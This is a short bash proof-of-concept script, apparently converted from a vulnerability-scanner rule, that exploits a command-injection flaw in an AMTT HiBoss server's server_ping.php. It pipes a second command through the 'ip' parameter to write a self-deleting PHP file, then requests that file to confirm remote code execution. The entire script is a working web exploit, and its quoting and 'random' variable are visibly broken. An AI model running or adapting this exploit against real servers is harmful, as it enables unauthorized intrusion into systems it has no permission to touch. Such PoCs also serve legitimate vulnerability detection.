#!/bin/bash
# Converted from pocs\amtt-hiboss-server-ping-rce.yml

r2="randomLowercase(10)"

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/manager/radius/server_ping.php?ip=127.0.0.1|echo%20"<?php%20echo%20md5($r2);unlink(__FILE__);?>">../../$r2.php&id=1"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe GET "$1/$r2.php"
